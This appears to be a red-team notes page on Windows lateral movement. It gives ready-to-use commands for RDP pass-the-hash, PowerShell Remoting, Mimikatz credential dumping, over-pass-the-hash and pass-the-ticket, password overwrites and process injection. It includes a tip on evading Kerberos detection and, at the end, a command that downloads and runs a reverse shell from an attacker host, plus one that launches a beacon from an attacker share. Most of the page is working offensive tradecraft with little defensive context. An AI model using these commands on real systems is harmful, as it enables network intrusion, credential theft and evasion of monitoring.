---
title: Windows Lateral Movement
---

## RDP

RDP is a multichannel network protocol developed by Microsoft and is used for communication between Terminal Servers and their clients.

> **Note**: `mstsc.exe` is commonly used by sysadmins, so this technique blends in with normal network traffic patterns.

Connecting to a workstation with Remote Desktop will disconnect any existing session. The `/admin` flag allows us to connect to the admin session, which does not disconnect the current user if we perform the login with the same user.

```
mstsc.exe   <-- from windows
xfreerdp /v:ip /u:user /p:pass <-- from linux
```

### Restricted admin mode

Restricted Admin Mode is an RDP security feature introduced by Microsoft to prevent administrator credentials from being exposed on the remote computer they connect to.

Although Restricted Admin Mode was designed to protect credentials, it introduces a paradox: it can facilitate Pass-the-Hash attacks over RDP.

Restricted admin mode is disabled by default, but the setting can be controlled through the DisableRestrictedAdmin registry entry at the following path `HKLM:\System\CurrentControlSet\Control\Lsa`

```powershell
Remove-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Lsa" -Name DisableRestrictedAdmin
```

> **Note**: We need to remove the registry key from the target machine, so we need to connect them via other protocol such as `PS-Remoting`.

How to abuse Restricted admin mode:

* With Mimikatz in windows:

```
mimikatz # privilege::debug
mimikatz # !processprotect /process:lsass.exe /remove
mimikatz # sekurlsa::pth /user:admin /domain:corp /ntlm:<NTLM> /run:"mstsc.exe /restrictedadmin"
```

* In linux `xfreerpd` supports it:

```
xfreerdp /v:ip /u:user /pth:NTLM
```

### RDP as a Console

`SharpRDP` is a csharp app that uses the non-scriptable interfaces exposed by `mstscax.dll` to perform authentication in the same way as `mstsc.exe`.

```
C:\> SharpRDP.exe computername=server01 command="powershell whoami" username=corp\benjugat password=pass
[-] Logon Error           :  -2 - ARBITRATION_CODE_CONTINUE_LOGON
[+] Connected to          :  server01
[+] User not currently logged in, creating new session
[+] Execution priv type   :  non-elevated
[+] Executing notepad
[+] Disconnecting from    :  server01
[+] Connection closed     :  server01
```

## PowerShell Remoting

Once a machine is compromised, we need to jump to others in order to find more valuable targets. For that task we can use `PowerShell Remoting` which is increasingly used in enterprises and enabled by default on Server 2012 onwards. PowerShell Remoting uses WinRM protocol, so you can check `evil-winrm` tool. Admin privileges on the target machineis needed.

> **Note**: Maybe you need to enable remoting `Enable-PSRemoting` on a Desktop windows machine and Admin privs are required.

You can get a elevated shell (`NT AUTHORITY\SYSTEM`) on the remote server if the credentials of the user administrator are used to authenticate (default setting).

Powershell stores the historial in:

```powershell
PS C:\> (Get-PSReadlineOption).HistorySavePath
C:\Users\benjugat\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

### Using Credentials

We can use other credentials:
```
$user='WORKGROUP\User'; 
$pass='passwd';
$cred = (New-Object System.Management.Automation.PSCredential $user,(ConvertTo-SecureString $pass -AsPlainText -Force))
```
And use it with the parameter `-Credential`

> **Note**: If password is not declared a prompt will be shown in order to enter manually.

### Creating a Session

There are two types of PowerShell Remoting:

* **One-to-One**: It is interactively login to another machine. Create a new session on the target machine so runs in a new process (wsmprovhost). 

```powershell
Enter-PSSession -ComputerName machine01.corp.local
Enter-PSSession -ComputerName machine01.corp.local -Credential $cred
Enter-PSSession -ComputerName machine01.corp.local -Credential corp\user
```
We can also first create the session and append to it later.

```powershell
$sess = New-PSSession -ComputerName machine01.corp.local
Enter-PSSession -Session $sess
```
> **Note**: We can put a session in background if the session is stored in a variable. Very useful.


* **One-to-Many**: It is also known as Fan-out remoting. It is a non-interactive shell but we can execute commands parallely. Is useful to run commmands and scripts on multiple remote computers, in disconnected sessions and as a background job.

```powershell
Invoke-Command -ComputerName machine01.corp.local -ScriptBlock {whoami;hostname}
Invoke-Command -ComputerName (Get-Content .\servers.txt)
Invoke-Command -ComputerName machine01.corp.local -FilePath .\file.ps1
```
> **Note**: One of the best things in PowerShell to do PassTheHash, using credentials and executing commands on multiple remote computers.

> **RedTeam Note**: Since admin privs are needed is a useful tool to check if the user has admin privs on the target machine.

### Execute locally loaded funcitons on the remote machine

We can execute locally loaded function on the remote machine.

```powershell
Invoke-Command -ScriptBlock ${function:Get-PassHashes} -ComputerName (Get-Content .\servers.txt)
Invoke-Command -ScriptBlock ${function:Get-PassHashes} -ArgumentList "-List hello" -ComputerName (Get-Content .\servers.txt)
```
### Load a script remotely

we can load a script remotely.

```powershell
Invoke-Command -FilePath .\hello.ps1 -Session $sess
Enter-PSSession -Session $sess

[machine01.corp.local]: PS C:\> hello
Hello World!
```
### Execute "Stateful" commands

We can execute "Stateful" commands.

```powershell
$sess = New-PSSession -ComputerName server1
Invoke-Command -Session $sess -ScriptBlock {$proc = Get-Process}
Invoke-Command -Session $sess -ScriptBlock {$proc.Name}
```
### Transfering files

We can also transfer files with PSRemoting and `Copy-Item`
```
$sess = New-PSSession -ComputerName server1
Copy-Item C:\Windows\remote_file.txt C:\Windows\local_file.txt -FromSession $sess
Copy-Item C:\Windows\local_file.txt C:\Windows\remote_file.txt -ToSession $sess
```

### JEA - Just Enough Administration

Just Enough Administration (JEA) is a PowerShell security feature designed to enforce the principle of least privilege by allowing users to perform specific administrative tasks without granting them full administrative privileges. JEA uses restricted PowerShell sessions, role-based access control (RBAC), and predefined role capabilities to limit the commands, parameters, and resources available to users. It helps reduce the attack surface, mitigate privilege escalation risks, and improve accountability through logging and auditing of administrative activities.

Since JEA is enforced by PowerShell and not Active Directory, it can be very tricky to enumerate as no attributes are required in Active Directory for JEA to work.

JEA is dependent on PS-Remoting, so we could run scans in the network to check which machines have the required ports open.

> **Note**: If `SessionType` in JEA is set to `Default`, we would operate with `FullLanguage`. `RestrictedRemoteServer` is the strictest `SessionType`.

Maybe we have access to the computer but we need to use the properly configuration file.

```
PS C:\> Enter-PSSession -ComputerName files02
Enter-PSSession : Connecting to remote server files02 failed with the following error message : Access is denied. For
more information, see the about_Remote_Troubleshooting Help topic.
At line:1 char:1
+ Enter-PSSession -ComputerName files02
+ ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : InvalidArgument: (files02:String) [Enter-PSSession], PSRemotingTransportException
    + FullyQualifiedErrorId : CreateRemoteRunspaceFailed

PS C:\> Enter-PSSession -ComputerName files02 -ConfigurationName j_fs02
[files02]: PS>
```

We can use `Get-Command` to check which cmdlets we have available.

```
[files02]: PS>Get-Command
CommandType     Name    
Function        Clear-Host
Function        Exit-PSSession
Function        Get-Command
Function        Get-FormatData
Function        Get-Help
Function        Measure-Object
Function        Out-Default
Function        Select-Object
Cmdlet          Copy-Item   
```

#### Copy-Item

If we have `Copy-Item` cmdlet we can make several things since we are sysadmins.

* **DLL Hijacking / DLL Sideloading**

### JIT - Just-In-Time

Just-In-Time (JIT) administration is a security approach designed to minimize the risks associated with permanent administrative privileges by granting elevated access only when needed and for a limited period of time. JIT typically involves temporary role assignments, approval workflows, and automatic privilege revocation once the predefined time expires. This approach helps reduce the attack surface, limit the exposure of privileged accounts, mitigate privilege escalation and lateral movement risks, and enforce the principle of least privilege.

When JIT is used in combination with Active Directory, however, the **Privileged Access Management Feature (PAM)** must be enabled.

* ADModule:
```
PS C:\Tools> Get-ADOptionalFeature -Filter *
...

FeatureGUID        : ec43e873-cce8-4640-b4ab-07ffe4ab5bcd
RequiredDomainMode :
RequiredForestMode : Windows2016Forest
IsDisableable      : False
FeatureScope       : {ForestOrConfigurationSet}
DistinguishedName  : CN=Privileged Access Management Feature,CN=Optional Features,CN=Directory Service,CN=Windows NT,CN=Services,CN=Configuration,DC=corp,DC=com
Name               : Privileged Access Management Feature
ObjectClass        : msDS-OptionalFeature
ObjectGuid         : 1ceabe8d-4564-4e67-9322-c9a7716d16e8
PropertyNames      : {DistinguishedName, EnabledScopes, FeatureGUID, FeatureScope...}
AddedProperties    : {}
RemovedProperties  : {}
ModifiedProperties : {}
PropertyCount      : 10
```

Its also posible to find a JIT manager web application on the management server.



## Dump credentials

Once we have administrator privileges on the target machine we can dump credentials with `Invoke-Mimikatz`. See this section:

[https://mvc1009.github.io/hackingnotes/post-exploitation/get-credentials/](../post-exploitation/get-credentials.md).

To avoid save mimikatz on disk we need to load remotely.

```powershell
Invoke-Command -FilePath .\Invoke-Mimikatz.ps1 -Session $sess
Invoke-Command -Session $sess -ScriptBlock {Invoke-Mimikatz -DumpCreds}
```
Or we can execute locally loaded functions.

```powershell
. .\Invoke-Mimikatz.ps1
Invoke-Command -Session $sess -ScriptBlock {function:Invoke-Mimikatz -DumpCreds}
```

## Over-Pass-the-Hash / Pass-The-Key

Abusing kerberos functionality we can execute commands as another user by only knowing the NTLM hash.

* Invoke-Mimikatz

```powershell
Invoke-Mimikatz -Command '"sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:<ntlmhash> /run:powershell.exe"'
```

> **RedTeam Note**: There is a different in encryption type for timestamp between a normal `krb-as-req` and one using the Over-Pass-the-hash `krb-as-req`
> * Over-Pass-the-hash krb-as-req etype flag: `eTYPE-ARCFOUR-HMAC-MD5 (23)`
> * Normal krb-as-req etype flag: `eTYPE-AES256-CTS-HMAC-SHA1-96 (18)`
>
> To reduce the cahnces of detection use `aes256`, `aes128` and `NTLM(RC4)` together.

```powershell
Invoke-Mimikatz -Command '"sekurlsa::pth /user:Administrator /domain:corp.local /aes256:<aes256> /aes128:<aes128> /ntlm:<ntlmhash> /run:powershell.exe"'
```

* Rubeus

```
.\Rubeus.exe asktgt /domain:dollarcorp.moneycorp.local /user:srvadmin /rc4:a98e18228819e8eec3dfa33cb68b0728 /ptt
```

## Pass-The-Ticket

We can use the tickets that are save to a `.kirbi` file. 

* Invoke-Mimikatz

```
Invoke-Mimikatz -Command '"kerberos::ptt ticket.kirbi"'
```

* Rubeus

```powershell
.\Rubeus.exe ptt /ticket:ticket.kirbi
.\Rubeus.exe ptt /ticket:<base64ticket>
```

## Manipulating User Passwords with Mimikatz 

Mimikatz supports the ability to manipulate user password, so we can change the password to a new one and restore it later.

```powershell
Invoke-Mimikatz -Command '"lsadump::changentlm /server:dc01 /user:jeff /old:<NTLM> /newpassword:<NTLM2>"'
```

```powershell
Invoke-Mimikatz -Command '"lsadump::setntlm /server:dc01 /user:jeff /ntlm:<NTLM>"'
```

* [https://stealthbits.com/blog/manipulating-user-passwords-with-mimikatz/](https://stealthbits.com/blog/manipulating-user-passwords-with-mimikatz/)

## Process Injection / Access Tokens

We can also inject our shellcode or our binary to a process running by a user. Notice that **elevated privileges are needed**.

* [https://github.com/S3cur3Th1sSh1t/SharpImpersonation](https://github.com/S3cur3Th1sSh1t/SharpImpersonation)

Get a list of running processes:
```
.\SharpImpersonation.exe list elevated
```

Inject on a process which is run by a specific user:
```
.\SharpImpersonation.exe user:CORP\jwick binary:"powershell.exe"
.\SharpImpersonation.exe user:CORP\jwick binary:"powershell.exe IEX(New-Object Net.WebClient).DownloadString('http://ipkali/rev.ps1')"
.\SharpImpersonation.exe user:CORP\jwick binary:"\\evil.corp.local\share\beacon.exe"
```
